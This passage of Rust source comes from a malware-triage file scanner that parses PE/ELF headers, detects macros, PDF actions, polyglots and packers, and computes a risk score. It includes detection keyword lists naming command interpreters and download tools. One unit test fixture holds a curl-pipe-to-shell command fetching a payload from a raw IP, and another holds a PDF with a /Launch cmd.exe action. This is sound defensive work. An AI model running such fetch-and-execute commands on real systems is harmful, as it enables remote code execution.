        macro_indicators: indicators.clone(),
        has_external_links: !external_links.is_empty(),
        external_links,
        pdf_actions: indicators,
        has_javascript: has_js,
        has_launch_action: false,
        has_open_action: false,
    }
}

fn check_lnk_payloads(data: &[u8]) -> MacroResult {
    let text = String::from_utf8_lossy(&data[..data.len().min(512 * 1024)]).to_lowercase();
    let mut indicators = Vec::new();
    let mut has_launch = false;

    for kw in &["powershell", "cmd.exe", "mshta", "wscript", "cscript", "rundll32", "certutil", "bitsadmin"] {
        if text.contains(kw) {
            indicators.push(kw.to_string());
            has_launch = true;
        }
    }

    MacroResult {
        has_macros: has_launch,
        macro_indicators: indicators.clone(),
        has_external_links: false,
        external_links: Vec::new(),
        pdf_actions: indicators,
        has_javascript: false,
        has_launch_action: has_launch,
        has_open_action: false,
    }
}

pub fn compute_byte_histogram(data: &[u8]) -> Vec<u64> {
    // 16 buckets covering 0x00..0xFF (each bucket = 16 byte values)
    let mut buckets = vec![0u64; 16];
    let step = (data.len() / 2_000_000).max(1);
    for &b in data.iter().step_by(step) {
        buckets[(b >> 4) as usize] += 1;
    }
    buckets
}

pub fn collect_format_notes(
    magic: &MagicResult,
    pe_info: Option<&PeInfo>,
    elf_info: Option<&ElfInfo>,
    polyglot: &PolyglotResult,
    macros: &MacroResult,
) -> Vec<String> {
    let mut notes = Vec::new();
    if let Some(pe) = pe_info {
        for sec in &pe.sections {
            let n = sec.name.to_uppercase();
            if n.contains("UPX") || n.contains("ASPACK") || n.contains("THEMIDA") || n.contains("VMP") {
                notes.push(format!("Packer section detected: {}", sec.name));
            }
        }
        if !pe.has_signature {
            notes.push("PE binary is not Authenticode-signed".to_string());
        }
    }
    if let Some(elf) = elf_info {
        if !elf.has_nx {
            notes.push("ELF missing NX (Non-Executable stack) marker".to_string());
        }
        if !elf.has_pie {
            notes.push("ELF compiled without PIE (ASLR)".to_string());
        }
    }
    if magic.detected_kind == FileKind::Svg && macros.has_javascript {
        notes.push("SVG contains active script / XSS vector".to_string());
    }
    if magic.detected_kind == FileKind::Lnk && macros.has_launch_action {
        notes.push("Windows LNK shortcut invokes command interpreter".to_string());
    }
    if polyglot.trailing_data_detected {
        notes.push(format!("Appended trailing payload: {} bytes", polyglot.trailing_bytes));
    }
    notes
}

fn check_pdf_actions(data: &[u8]) -> MacroResult {
    let text = String::from_utf8_lossy(data);
    let mut actions = Vec::new();
    let mut has_js = false;
    let mut has_launch = false;
    let mut has_open = false;

    for keyword in &["/JavaScript", "/JS", "/OpenAction", "/Launch", "/URI", "/SubmitForm", "/RichMedia"] {
        if text.contains(keyword) {
            actions.push(keyword.to_string());
            if *keyword == "/JavaScript" || *keyword == "/JS" {
                has_js = true;
            }
            if *keyword == "/Launch" {
                has_launch = true;
            }
            if *keyword == "/OpenAction" {
                has_open = true;
            }
        }
    }

    // External URLs in PDF
    let external_links: Vec<String> = RE_URL
        .find_iter(data)
        .take(100)
        .map(|m| String::from_utf8_lossy(m.as_bytes()).into_owned())
        .collect();

    MacroResult {
        has_macros: has_js || has_launch || has_open,
        macro_indicators: actions.clone(),
        has_external_links: !external_links.is_empty(),
        external_links,
        pdf_actions: actions,
        has_javascript: has_js,
        has_launch_action: has_launch,
        has_open_action: has_open,
    }
}

fn check_ole_macros(data: &[u8]) -> MacroResult {
    // Look for VBA magic bytes in OLE2 stream
    let has_vba = data.windows(10).any(|w| {
        w == b"vbaProject" || w.starts_with(b"\xd0\xcf\x11\xe0") && data.windows(3).any(|w2| w2 == b"VBA")
    });

    let text = String::from_utf8_lossy(data);
    let mut indicators = Vec::new();

    for keyword in &["AutoOpen", "AutoClose", "Document_Open", "Workbook_Open", "Shell", "CreateObject", "WScript"] {
        if text.contains(keyword) {
            indicators.push(keyword.to_string());
        }
    }

    MacroResult {
        has_macros: has_vba || !indicators.is_empty(),
        macro_indicators: indicators,
        has_external_links: false,
        external_links: Vec::new(),
        pdf_actions: Vec::new(),
        has_javascript: false,
        has_launch_action: false,
        has_open_action: false,
    }
}

fn check_ooxml_macros(data: &[u8]) -> MacroResult {
    // OOXML is a ZIP, look for vbaProject.bin inside
    let cursor = std::io::Cursor::new(data);
    let mut has_vba = false;
    let mut external_links = Vec::new();

    if let Ok(mut archive) = zip::ZipArchive::new(cursor) {
        for i in 0..archive.len() {
            if let Ok(mut file) = archive.by_index(i) {
                let name = file.name().to_lowercase();
                if name.contains("vbaproject.bin") {
                    has_vba = true;
                }
                if name.contains("externallinks") || name.contains("external") {
                    let mut content = Vec::new();
                    let _ = file.read_to_end(&mut content);
                    for m in RE_URL.find_iter(&content).take(100) {
                        external_links.push(String::from_utf8_lossy(m.as_bytes()).into_owned());
                    }
                }
            }
        }
    }

    MacroResult {
        has_macros: has_vba,
        macro_indicators: if has_vba { vec!["vbaProject.bin".to_string()] } else { Vec::new() },
        has_external_links: !external_links.is_empty(),
        external_links,
        pdf_actions: Vec::new(),
        has_javascript: false,
        has_launch_action: false,
        has_open_action: false,
    }
}

fn check_rtf_macros(data: &[u8]) -> MacroResult {
    let text = String::from_utf8_lossy(data);
    let mut indicators = Vec::new();

    for keyword in &["\\objemb", "\\object", "\\objocx", "objdata", "\\fldrslt"] {
        if text.contains(keyword) {
            indicators.push(keyword.to_string());
        }
    }

    MacroResult {
        has_macros: !indicators.is_empty(),
        macro_indicators: indicators,
        has_external_links: false,
        external_links: Vec::new(),
        pdf_actions: Vec::new(),
        has_javascript: false,
        has_launch_action: false,
        has_open_action: false,
    }
}

// ─── ELF parsing ─────────────────────────────────────────────────────────────

pub fn parse_elf(data: &[u8]) -> Option<ElfInfo> {
    if data.len() < 64 {
        return None;
    }
    if !data.starts_with(b"\x7fELF") {
        return None;
    }

    let is_64bit = data[4] == 2;
    let is_le = data[5] == 1;

    let arch = match if is_le { data[18] as u16 | ((data[19] as u16) << 8) } else { ((data[18] as u16) << 8) | data[19] as u16 } {
        0x03 => "x86 (32-bit)",
        0x3e => "x86-64",
        0x28 => "ARM",
        0xb7 => "AArch64 (ARM64)",
        0xf3 => "RISC-V",
        0x08 => "MIPS",
        _ => "Unknown",
    }.to_string();

    let entry_point = if is_64bit && is_le && data.len() >= 32 {
        let ep = u64::from_le_bytes(data[24..32].try_into().unwrap_or([0u8; 8]));
        format!("0x{:016x}", ep)
    } else {
        "N/A".to_string()
    };

    // Check for interpreter (PT_INTERP segment)
    let interpreter = extract_elf_interpreter(data);

    // Simple section parsing
    let sections = parse_elf_sections(data, is_64bit, is_le);

    // Check security flags (simplified heuristics)
    let has_pie = sections.iter().any(|s| s.name == ".got.plt");
    let has_nx = sections.iter().any(|s| s.name == ".note.gnu.property");
    let has_relro = sections.iter().any(|s| s.name == ".data.rel.ro");

    // Extract printable strings as dynamic lib names (simplified)
    let dynamic_libs = extract_elf_dynamic_libs(data);

    // Check if stripped (no .symtab)
    let is_stripped = !sections.iter().any(|s| s.name == ".symtab");

    // Symbol export (simplified)
    let symbols_exported: Vec<String> = Vec::new();

    Some(ElfInfo {
        arch,
        entry_point,
        is_stripped,
        has_nx,
        has_pie,
        has_relro,
        interpreter,
        sections,
        dynamic_libs,
        symbols_exported,
    })
}

fn extract_elf_interpreter(data: &[u8]) -> Option<String> {
    // Look for /lib/ld or /lib64/ld in the binary
    let markers = [b"/lib/ld" as &[u8], b"/lib64/ld", b"/usr/lib/ld"];
    for marker in &markers {
        if let Some(pos) = data.windows(marker.len()).position(|w| w == *marker) {
            let end = data[pos..]
                .iter()
                .position(|&b| b == 0)
                .unwrap_or(64);
            if let Ok(s) = std::str::from_utf8(&data[pos..pos + end]) {
                return Some(s.to_string());
            }
        }
    }
    None
}

fn parse_elf_sections(data: &[u8], is_64bit: bool, is_le: bool) -> Vec<ElfSection> {
    let mut sections = Vec::new();
    // ELF section header table parsing (simplified)
    // For 64-bit LE ELF
    if !is_64bit || !is_le || data.len() < 64 {
        return sections;
    }

    let shoff = u64::from_le_bytes(data[40..48].try_into().unwrap_or([0u8; 8])) as usize;
    let shentsize = u16::from_le_bytes(data[58..60].try_into().unwrap_or([0u8; 2])) as usize;
    let shnum = u16::from_le_bytes(data[60..62].try_into().unwrap_or([0u8; 2])) as usize;
    let shstrndx = u16::from_le_bytes(data[62..64].try_into().unwrap_or([0u8; 2])) as usize;

    if shoff == 0 || shentsize < 64 || shnum == 0 || shoff + shnum * shentsize > data.len() {
        return sections;
    }

    // Get string table section
    let strtab_offset = shoff + shstrndx * shentsize;
    if strtab_offset + 64 > data.len() {
        return sections;
    }
    let strtab_sh_off = u64::from_le_bytes(data[strtab_offset + 24..strtab_offset + 32].try_into().unwrap_or([0u8; 8])) as usize;
    let strtab_sh_size = u64::from_le_bytes(data[strtab_offset + 32..strtab_offset + 40].try_into().unwrap_or([0u8; 8])) as usize;

    for i in 0..shnum.min(64) {
        let sh_start = shoff + i * shentsize;
        if sh_start + shentsize > data.len() {
            break;
        }

        let sh_name_idx = u32::from_le_bytes(data[sh_start..sh_start + 4].try_into().unwrap_or([0u8; 4])) as usize;
        let sh_flags = u64::from_le_bytes(data[sh_start + 8..sh_start + 16].try_into().unwrap_or([0u8; 8]));
        let sh_size = u64::from_le_bytes(data[sh_start + 32..sh_start + 40].try_into().unwrap_or([0u8; 8]));

        let name = if strtab_sh_off > 0
            && strtab_sh_off + sh_name_idx < data.len()
            && strtab_sh_off + sh_name_idx < strtab_sh_off + strtab_sh_size
        {
            let start = strtab_sh_off + sh_name_idx;
            let end = data[start..]
                .iter()
                .position(|&b| b == 0)
                .unwrap_or(32);
            std::str::from_utf8(&data[start..start + end])
                .unwrap_or("")
                .to_string()
        } else {
            format!("<sect_{}>", i)
        };

        let mut flags_str = String::new();
        if sh_flags & 0x2 != 0 { flags_str.push('A'); }
        if sh_flags & 0x4 != 0 { flags_str.push('X'); }
        if sh_flags & 0x1 != 0 { flags_str.push('W'); }

        if !name.is_empty() {
            sections.push(ElfSection {
                name,
                size: sh_size,
                flags: flags_str,
            });
        }
    }

    sections
}

fn extract_elf_dynamic_libs(data: &[u8]) -> Vec<String> {
    let mut libs = Vec::new();
    let mut seen = HashSet::new();
    let scan_slice = &data[..data.len().min(MAX_IOC_HEAD_BYTES)];
    for m in RE_SO_LIB.find_iter(scan_slice) {
        let lib = String::from_utf8_lossy(m.as_bytes()).into_owned();
        if seen.insert(lib.clone()) {
            libs.push(lib);
            if libs.len() >= 128 {
                break;
            }
        }
    }
    libs
}

// ─── PE parsing (basic) ──────────────────────────────────────────────────────

pub fn parse_pe(data: &[u8]) -> Option<PeInfo> {
    if !data.starts_with(b"MZ") || data.len() < 64 {
        return None;
    }

    let pe_offset = u32::from_le_bytes(data[60..64].try_into().ok()?) as usize;
    if pe_offset + 24 > data.len() {
        return None;
    }
    if &data[pe_offset..pe_offset + 4] != b"PE\0\0" {
        return None;
    }

    let machine = u16::from_le_bytes(data[pe_offset + 4..pe_offset + 6].try_into().ok()?);
    let arch = match machine {
        0x8664 => "x86-64 (AMD64)",
        0x014c => "x86 (i386)",
        0xAA64 => "AArch64",
        0x01c4 => "ARM (Thumb-2)",
        _ => "Unknown",
    }.to_string();

    let characteristics = u16::from_le_bytes(data[pe_offset + 22..pe_offset + 24].try_into().ok()?);
    let is_dll = characteristics & 0x2000 != 0;

    let timestamp = u32::from_le_bytes(data[pe_offset + 8..pe_offset + 12].try_into().ok()?);
    let timestamp_str = format!("0x{:08X} (Unix epoch)", timestamp);

    let opt_magic = u16::from_le_bytes(data[pe_offset + 24..pe_offset + 26].try_into().ok()?);
    let is_pe32plus = opt_magic == 0x20B;

    let entry_point_offset = if is_pe32plus { 40 } else { 40 };
    let ep = if pe_offset + entry_point_offset + 4 <= data.len() {
        u32::from_le_bytes(data[pe_offset + entry_point_offset..pe_offset + entry_point_offset + 4].try_into().ok()?)
    } else {
        0
    };
    let entry_point = format!("0x{:08x}", ep);

    let subsystem_offset = if is_pe32plus { 92 } else { 92 };
    let subsystem = if pe_offset + subsystem_offset + 2 <= data.len() {
        match u16::from_le_bytes(data[pe_offset + subsystem_offset..pe_offset + subsystem_offset + 2].try_into().ok()?) {
            2 => "Windows GUI",
            3 => "Windows Console",
            9 => "Windows CE GUI",
            _ => "Unknown",
        }
    } else {
        "Unknown"
    }.to_string();

    // Extract imported DLL names
    let imports = extract_pe_imports(data, pe_offset, is_pe32plus);

    // Parse sections
    let sections = parse_pe_sections(data, pe_offset);

    // Check Authenticode signature via PE Optional Header Security DataDirectory[4] (O(1))
    let sec_dir_offset = pe_offset + 24 + if is_pe32plus { 144 } else { 128 };
    let has_signature = if sec_dir_offset + 8 <= data.len() {
        let sec_va = u32::from_le_bytes(data[sec_dir_offset..sec_dir_offset + 4].try_into().unwrap_or([0u8; 4]));
        let sec_size = u32::from_le_bytes(data[sec_dir_offset + 4..sec_dir_offset + 8].try_into().unwrap_or([0u8; 4]));
        sec_va > 0 && sec_size > 0
    } else {
        false
    };

    Some(PeInfo {
        arch,
        entry_point,
        is_dll,
        subsystem,
        imports,
        sections,
        timestamp: timestamp_str,
        has_signature,
    })
}

fn extract_pe_imports(data: &[u8], _pe_offset: usize, _is_pe32plus: bool) -> Vec<String> {
    let mut imports = Vec::new();
    let mut seen = HashSet::new();
    let scan_slice = &data[..data.len().min(MAX_IOC_HEAD_BYTES)];
    for m in RE_DLL_NAME.find_iter(scan_slice) {
        let dll = String::from_utf8_lossy(m.as_bytes()).into_owned();
        if seen.insert(dll.to_lowercase()) {
            imports.push(dll);
            if imports.len() >= 128 {
                break;
            }
        }
    }
    imports
}

fn parse_pe_sections(data: &[u8], pe_offset: usize) -> Vec<PeSection> {
    let mut sections = Vec::new();

    if pe_offset + 20 > data.len() {
        return sections;
    }

    let num_sections = u16::from_le_bytes(data[pe_offset + 6..pe_offset + 8].try_into().unwrap_or([0u8; 2])) as usize;
    let opt_header_size = u16::from_le_bytes(data[pe_offset + 20..pe_offset + 22].try_into().unwrap_or([0u8; 2])) as usize;

    let section_table_start = pe_offset + 24 + opt_header_size;

    for i in 0..num_sections.min(16) {
        let sec_start = section_table_start + i * 40;
        if sec_start + 40 > data.len() {
            break;
        }

        let name_bytes = &data[sec_start..sec_start + 8];
        let name = String::from_utf8_lossy(name_bytes)
            .trim_end_matches('\0')
            .to_string();

        let virtual_size = u32::from_le_bytes(data[sec_start + 8..sec_start + 12].try_into().unwrap_or([0u8; 4])) as u64;
        let raw_size = u32::from_le_bytes(data[sec_start + 16..sec_start + 20].try_into().unwrap_or([0u8; 4])) as u64;
        let raw_offset = u32::from_le_bytes(data[sec_start + 20..sec_start + 24].try_into().unwrap_or([0u8; 4])) as usize;

        let section_data = if raw_offset < data.len() {
            &data[raw_offset..data.len().min(raw_offset + raw_size as usize)]
        } else {
            &[]
        };

        let entropy = shannon_entropy(section_data);

        sections.push(PeSection {
            name,
            virtual_size,
            raw_size,
            entropy,
        });
    }

    sections
}

// ─── String extraction (zero-copy scan with IPC cap) ──────────────────────────

pub fn extract_strings(data: &[u8], min_len: usize) -> Vec<StringEntry> {
    let mut strings = Vec::with_capacity(MAX_STRINGS_COUNT.min(512));
    let scan_slice = &data[..data.len().min(MAX_STRINGS_HEAD_BYTES)];
    let mut start: Option<usize> = None;

    for (i, &b) in scan_slice.iter().enumerate() {
        if b.is_ascii_graphic() || b == b' ' || b == b'\t' {
            if start.is_none() {
                start = Some(i);
            }
        } else if let Some(s_idx) = start.take() {
            let len = i - s_idx;
            if len >= min_len {
                if let Ok(s) = std::str::from_utf8(&scan_slice[s_idx..i]) {
                    strings.push(StringEntry {
                        value: s[..s.len().min(256)].to_string(),
                        offset: s_idx as u64,
                        encoding: "ASCII".to_string(),
                        length: len,
                    });
                    if strings.len() >= MAX_STRINGS_COUNT {
                        return strings;
                    }
                }
            }
        }
    }

    if let Some(s_idx) = start {
        let len = scan_slice.len() - s_idx;
        if len >= min_len && strings.len() < MAX_STRINGS_COUNT {
            if let Ok(s) = std::str::from_utf8(&scan_slice[s_idx..]) {
                strings.push(StringEntry {
                    value: s[..s.len().min(256)].to_string(),
                    offset: s_idx as u64,
                    encoding: "ASCII".to_string(),
                    length: len,
                });
            }
        }
    }

    strings
}

// ─── Risk scoring ─────────────────────────────────────────────────────────────

pub fn compute_risk(
    magic: &MagicResult,
    entropy: &EntropyResult,
    iocs: &[IocEntry],
    polyglot: &PolyglotResult,
    macros: &MacroResult,
    pe_info: Option<&PeInfo>,
) -> RiskScore {
    let mut factors: Vec<RiskFactor> = Vec::new();
    let mut total: u32 = 0;

    // Extension mismatch
    if magic.mismatch {
        factors.push(RiskFactor {
            description: "File extension does not match magic bytes (spoofing)".to_string(),
            weight: 25,
            severity: Severity::Critical,
        });
        total += 25;
    }

    // Polyglot
    if polyglot.trailing_data_detected {
        factors.push(RiskFactor {
            description: format!(
                "Trailing data ({} bytes) after image end marker — possible polyglot",
                polyglot.trailing_bytes
            ),
            weight: 20,
            severity: Severity::High,
        });
        total += 20;
    }

    if !polyglot.suspicious_archive_entries.is_empty() {
        factors.push(RiskFactor {
            description: format!(
                "{} hidden executable/script(s) in archive",
                polyglot.suspicious_archive_entries.len()
            ),
            weight: 15,
            severity: Severity::High,
        });
        total += 15;
    }

    // Macro/Script
    if macros.has_macros {
        factors.push(RiskFactor {
            description: "Document contains embedded macros or VBA code".to_string(),
            weight: 15,
            severity: Severity::High,
        });
        total += 15;
    }

    if macros.has_javascript {
        factors.push(RiskFactor {
            description: "PDF contains embedded JavaScript".to_string(),
            weight: 15,
            severity: Severity::High,
        });
        total += 15;
    }

    if macros.has_launch_action {
        factors.push(RiskFactor {
            description: "PDF has /Launch action (can execute programs)".to_string(),
            weight: 20,
            severity: Severity::Critical,
        });
        total += 20;
    }

    // High entropy (packed/obfuscated) — skip inherently compressed formats (.deb, .zip, .png, etc.)
    // For PE installers (NSIS/Inno/Electron Setup), the overlay archive has ~8.0 entropy while `.text` is normal (< 7.2).
    let pe_has_normal_code_section = pe_info
        .and_then(|pe| pe.sections.iter().find(|s| s.name == ".text" || s.name == "CODE"))
        .map(|s| s.entropy < 7.2)
        .unwrap_or(false);

    if !is_inherently_compressed(&magic.detected_kind) && !pe_has_normal_code_section {
        if entropy.is_encrypted {
            factors.push(RiskFactor {
                description: format!(
                    "Very high entropy ({:.2}) — likely encrypted or strongly obfuscated",
                    entropy.overall
                ),
                weight: 15,
                severity: Severity::High,
            });
            total += 15;
        } else if entropy.is_packed {
            factors.push(RiskFactor {
                description: format!(
                    "High entropy ({:.2}) — likely packed or compressed",
                    entropy.overall
                ),
                weight: 8,
                severity: Severity::Medium,
            });
            total += 8;
        }
    }

    // IOC severity
    for ioc in iocs {
        let w = match ioc.severity {
            Severity::Critical => 10,
            Severity::High => 6,
            Severity::Medium => 3,
            Severity::Low => 1,
            Severity::Info => 0,
        };
        if w > 0 {
            total += w;
            factors.push(RiskFactor {
                description: format!("[{}] {:?}: {}", format!("{:?}", ioc.severity), ioc.kind, ioc.value),
                weight: w,
                severity: ioc.severity.clone(),
            });
        }
    }

    // Cap at 100 and sort by weight desc
    total = total.min(100);
    factors.sort_by(|a, b| b.weight.cmp(&a.weight));
    factors.truncate(20);

    let level = match total {
        0..=15 => "CLEAN",
        16..=35 => "LOW",
        36..=55 => "MEDIUM",
        56..=75 => "HIGH",
        _ => "CRITICAL",
    }.to_string();

    RiskScore {
        score: total,
        level,
        factors,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_magic_spoofing_detection() {
        let mut fake_jpg = b"\x7fELF\x02\x01\x01\x00".to_vec();
        fake_jpg.resize(64, 0);
        let res = detect_file_kind(&fake_jpg, "jpg");
        assert_eq!(res.detected_kind, FileKind::Elf);
        assert!(res.mismatch);
    }

    #[test]
    fn test_deb_and_appimage_detection() {
        let deb = b"!<arch>\ndebian-binary   1234567890  0     0     100644  4         `\n2.0\n";
        assert_eq!(detect_file_kind(deb, "deb").detected_kind, FileKind::Deb);

        let mut appimage = vec![0u8; 64];
        appimage[0..4].copy_from_slice(b"\x7fELF");
        appimage[8..11].copy_from_slice(b"AI\x02");
        assert_eq!(detect_file_kind(&appimage, "AppImage").detected_kind, FileKind::AppImage);
    }

    #[test]
    fn test_polyglot_jpeg_trailing_elf() {
        let mut data = vec![0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x10, 0xFF, 0xD9];
        data.extend_from_slice(b"\x7fELF");
        data.resize(data.len() + 128, 0x41);
        let poly = check_polyglot(&data, &FileKind::Jpeg);
        assert!(poly.trailing_data_detected);
        assert_eq!(poly.trailing_kind, Some(FileKind::Elf));
    }

    #[test]
    fn test_pdf_macro_actions() {
        let pdf = b"%PDF-1.7\n1 0 obj << /OpenAction << /S /JavaScript /JS (app.alert(1)) >> /Launch (cmd.exe) >> endobj";
        let m = check_macros(pdf, &FileKind::Pdf);
        assert!(m.has_macros);
        assert!(m.has_javascript);
        assert!(m.has_launch_action);
        assert!(m.has_open_action);
    }

    #[test]
    fn test_entropy_and_iocs_and_risk() {
        let script = b"#!/bin/bash\ncurl http://185.220.101.1/payload.sh | sh\neval $(echo aGVsbG8= | base64 -d)\n";
        let magic = detect_file_kind(script, "sh");
        let entropy = compute_entropy(script);
        let iocs = extract_iocs(script, &magic.detected_kind);
        let poly = check_polyglot(script, &magic.detected_kind);
        let macros = check_macros(script, &magic.detected_kind);
        let risk = compute_risk(&magic, &entropy, &iocs, &poly, &macros, None);

        assert_eq!(magic.detected_kind, FileKind::ShellScript);
        assert!(entropy.overall > 3.0 && entropy.overall < 7.0);
        assert!(iocs.iter().any(|i| i.kind == IocKind::Ipv4 && i.value == "185.220.101.1"));
        assert!(iocs.iter().any(|i| i.kind == IocKind::DangerousCall));
        assert!(risk.score > 0 && risk.score <= 100);
    }

    #[test]
    fn test_large_pe_167mb_speed() {
        let mut data = vec![0x41u8; 167 * 1024 * 1024];
        data[0..2].copy_from_slice(b"MZ");
        data[60..64].copy_from_slice(&64u32.to_le_bytes());
        data[64..68].copy_from_slice(b"PE\0\0");
        data[68..70].copy_from_slice(&0x8664u16.to_le_bytes());
        data[88..90].copy_from_slice(&0x20Bu16.to_le_bytes());
        let sample = b"KERNEL32.dll\0VirtualAlloc\0https://example.org/test\0185.10.20.30\0";
        data[512..512 + sample.len()].copy_from_slice(sample);

        let start = std::time::Instant::now();
        let magic = detect_file_kind(&data, "exe");
        let ((hashes, entropy), ((iocs, strings), pe_info)) = rayon::join(
            || rayon::join(|| compute_hashes(&data), || compute_entropy(&data)),
            || rayon::join(|| rayon::join(|| extract_iocs(&data, &magic.detected_kind), || extract_strings(&data, 6)), || parse_pe(&data)),
        );
        let elapsed_ms = start.elapsed().as_millis();
        eprintln!("167MB PE analyzed in {} ms (hashes={}, blocks={}, iocs={}, strings={}, pe={})",
            elapsed_ms, hashes.sha256.len(), entropy.blocks.len(), iocs.len(), strings.len(), pe_info.is_some());
        assert_eq!(magic.detected_kind, FileKind::Pe);
        assert!(entropy.blocks.len() <= 260);
        assert!(elapsed_ms < 15_000, "167MB PE took too long: {}ms", elapsed_ms);
    }

    #[test]
    fn test_clean_deb_no_false_positives() {
        let mut deb = b"!<arch>\ndebian-binary   1234567890  0     0     100644  4         `\n2.0\n".to_vec();
        // Append high-entropy compressed-looking payload + repetitive ASCII table
        for i in 0..4096u32 {
            deb.push(((i * 73 + 19) % 256) as u8);
        }
        deb.extend_from_slice(b"AAAABBBBCCCCDDDDEEEEFFFFGGGGHHHHIIIIJJJJKKKKLLLLMMMMNNNNOOOOPPPPQQQQRRRR");
        let magic = detect_file_kind(&deb, "deb");
        let entropy = compute_entropy(&deb);
        let iocs = extract_iocs(&deb, &magic.detected_kind);
        let poly = check_polyglot(&deb, &magic.detected_kind);
        let macros = check_macros(&deb, &magic.detected_kind);
        let risk = compute_risk(&magic, &entropy, &iocs, &poly, &macros, None);

        assert_eq!(magic.detected_kind, FileKind::Deb);
        assert_eq!(risk.score, 0);
        assert_eq!(risk.level, "CLEAN");
        assert!(!is_likely_base64(b"AAAABBBBCCCCDDDDEEEEFFFFGGGGHHHHIIIIJJJJKKKKLLLLMMMMNNNNOOOOPPPPQQQQRRRR"));
        assert!(!is_likely_base64(b"imgCHConfigAppBuffersPotassiumVeryLongCamelCaseSymbolNameIdentifierXYZ"));
    }
}

